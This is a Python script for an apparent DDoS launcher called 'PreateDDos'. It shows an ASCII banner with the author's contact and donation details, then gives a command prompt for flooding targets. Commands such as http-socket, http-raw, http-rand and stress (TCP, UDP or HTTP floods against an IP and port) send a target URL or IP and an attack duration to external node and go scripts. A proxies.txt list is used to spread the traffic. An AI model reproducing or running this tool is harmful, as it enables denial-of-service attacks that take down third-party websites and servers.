from colorama import Fore, Back, Style
import socket
import os
import requests
import random
import getpass
import time
import sys

def clear():
    os.system('cls' if os.name == 'nt' else 'clear')

proxys = open('proxies.txt').readlines()
bots = len(proxys)

def banner():
    clear()
    print(Fore.BLUE + """
                     ══╦════════════════════════╦══  
             ╔═════════╩════════════════════════╩═════════╗
             ║         ADMIN: NGUYỄN THÀNH ĐẠT            ║      
             ║Support ══════════════════════════════════  ║     
             ║         Zalo:  0338368207                  ║      
             ║         Facebook: Facebook.com/Preatedy    ║
             ║════════════════════════════════════════════║
             ║                DONATE ME                   ║
             ║        Mb Bank: 82007888899999             ║
             ║        Momo: 0338368207                    ║
             ║        Tsr: 0338368207                     ║                                    
             ╚═════════╦════════════════════════╦═════════╝ 
                                           """)
    time.sleep(1.8)
    clear()

def si():
    print("Zalo/Call: 0338368207")
    print("Information: https://github.com/tdatdz")

def menu():
    time.sleep(2)
    clear()
    sys.stdout.write(f"PreateDDos Update 1.5.8")
    time.sleep(0.2)
    print(Fore.GREEN + "\nloading.")
    time.sleep(0.5)
    print(Fore.GREEN + "loading..")
    time.sleep(0.5)
    print(Fore.GREEN + "loading...")
    time.sleep(0.5)
    print(Fore.GREEN + "done..")
    clear()
    print(Back.RED+ 'PreateDDos By Nguyen Thanh Dat [12.dsut] ')
    print(Style.RESET_ALL + Fore.BLUE +  """
'████████::'████████::'████████::::'███::::'████████:'████████:'████████::'██:::'██:
 ██.... ██: ██.... ██: ██.....::::'██ ██:::... ██..:: ██.....:: ██.... ██:. ██:'██::
 ██:::: ██: ██:::: ██: ██::::::::'██:. ██::::: ██:::: ██::::::: ██:::: ██::. ████:::
 ████████:: ████████:: ██████:::'██:::. ██:::: ██:::: ██████::: ██:::: ██:::. ██::::
 ██.....::: ██.. ██::: ██...:::: █████████:::: ██:::: ██...:::: ██:::: ██:::: ██::::
 ██:::::::: ██::. ██:: ██::::::: ██.... ██:::: ██:::: ██::::::: ██:::: ██:::: ██::::
 ██:::::::: ██#:::. ██:████████: ██:::: ██:::: ██:::: ████████: ████████::::: ██::::
..:::::::::..:::::..::........::..:::::..:::::..:::::........::........::::::..:::::
                                  </>
                     ══╦════════════════════════╦══  
             ╔═════════╩════════════════════════╩═════════╗
             ║         ADMIN: NGUYỄN THÀNH ĐẠT            ║      
             ║Support ══════════════════════════════════  ║     
             ║         Zalo:  0338368207                  ║      
             ║         Facebook: Facebook.com/Preatedy    ║
             ║════════════════════════════════════════════║
             ║                DONATE ME                   ║
             ║        Mb Bank: 82007888899999             ║
             ║        Momo: 0338368207                    ║
             ║        Tsr: 0338368207                     ║                                    
             ╚═════════╦════════════════════════╦═════════╝



"""
)

def main():
    menu()
    while(True):
        cnc = input(Fore.RED+ '''@12.dsut/ ~> :''')
        if cnc == "layer7" or cnc == "LAYER7" or cnc == "L7" or cnc == "l7":
            ()
        elif cnc == "layer4" or cnc == "LAYER4" or cnc == "L4" or cnc == "l4":
            ()
        elif cnc == "amp" or cnc == "AMP" or cnc == "amp/game" or cnc == "amps/game" or cnc == "amps/games" or cnc == "amp/games" or cnc == "AMP/GAME":
            ()
        elif cnc == "special" or cnc == "SPECIAL" or cnc == "specialS" or cnc == "SPECIALS":
            ()
        elif cnc == "rule" or cnc == "RULES" or cnc == "rules" or cnc == "RULES" or cnc == "RULE34":
            ()
        elif cnc == "clear" or cnc == "CLEAR" or cnc == "CLS" or cnc == "cls":
            ()
        elif cnc == "ports" or cnc == "port" or cnc == "PORTS" or cnc == "PORT":
            ()
        elif cnc == "tools" or cnc == "tool" or cnc == "TOOLS" or cnc == "TOOL":
            ()
        elif cnc == "banner" or cnc == "BANNER" or cnc == "banners" or cnc == "BANNERS":
            ()

        elif "http-socket" in cnc:
            try:
                url = cnc.split()[1]
                per = cnc.split()[2]
                time = cnc.split()[3]
                os.system(f'node HTTP-SOCKET {url} {per} {time}')
                banner()
                os.system("cls" if os.name == "nt" else "clear")
                print(Fore.GREEN + "Thực thi lệnh thành công!")
            except IndexError:
                print(Fore.RED +'Usage: http-socket <url> <per> <time>')
                print(Fore.RED +'Example: http-socket https://github.com/tdatdz 5000 60')

        elif "http-raw" in cnc:
            try:
                url = cnc.split()[1]
                time = cnc.split()[2]
                os.system(f'node HTTP-RAW {url} {time}')
                banner()
                os.system("cls" if os.name == "nt" else "clear")
                print(Fore.GREEN + "Thực thi lệnh thành công!")
            except IndexError:
                print(Fore.RED +'Usage: http-raw <url> <time>')
                print(Fore.RED +'Example: http-raw https://github.com/tdatdz 60')

        elif "http-requests" in cnc:
            try:
                url = cnc.split()[1]
                time = cnc.split()[2]
                os.system(f'node HTTP-REQUESTS {url} {time}')
                banner()
                os.system("cls" if os.name == "nt" else "clear")
                print(Fore.GREEN + "Thực thi lệnh thành công!")
            except IndexError:
                print(Fore.RED +'Usage: http-requests <url> <time>')
                print(Fore.RED +'Example: http-requests https://github.com/tdatdz 60')

        elif "stress" in cnc:
            try:
                ip = cnc.split()[1]
                port = cnc.split()[2]
                mode = cnc.split()[3]
                conn = cnc.split()[4]
                time = cnc.split()[5]
                out = cnc.split()[6]
                os.system(f'go run stress.go {ip} {port} {mode} {conn} {time} {out}')
                banner()
                os.system("cls" if os.name == "nt" else "clear")
                print(Fore.GREEN + "Thực thi lệnh thành công!")
            except IndexError:
                print(Fore.RED +'Usage: stress <ip> <port> <mode> <connection> <seconds> <timeout>')
                print(Fore.RED +'MODE: [1] TCP')
                print(Fore.RED +'      [2] UDP')
                print(Fore.RED +'      [3] HTTP')
                print(Fore.RED +'Example: stress 1.1.1.1 80/443 3 1250 60 5')

        elif "http-rand" in cnc:
            try:
                url = cnc.split()[1]
                time = cnc.split()[2]
                os.system(f'node HTTP-RAND.js {url} {time}')
                banner()
                os.system("cls" if os.name == "nt" else "clear")
                print(Fore.GREEN + "Thực thi lệnh thành công!")
            except IndexError:
                print(Fore.RED +'Usage: http-rand <url> <time>')
                print(Fore.RED +'Example: http-rand https://github.com/tdatdz 60')

        elif "sever" in cnc:
            try:
                url = cnc.split()[1]
                method = cnc.split()[2]
                os.system(f'go run sever.go -site {url} -data {method}')
                banner()
                os.system("cls" if os.name == "nt" else "clear")
                print(Fore.GREEN + "Thực thi lệnh thành công!")
            except IndexError:
                print(Fore.RED +'Usage: sever <url> METHODS<GET/POST>')
                print(Fore.RED +'Example: sever https://github.com/tdatdz GET')

        elif "info" in cnc:
            print(f'''
[https://github.com/tdatdz]

            ''')
        else:
            try:
                cmmnd = cnc.split()[0]
                print("Command: [ " + cmmnd + " ] Not Found!")
            except IndexError:
                pass
main()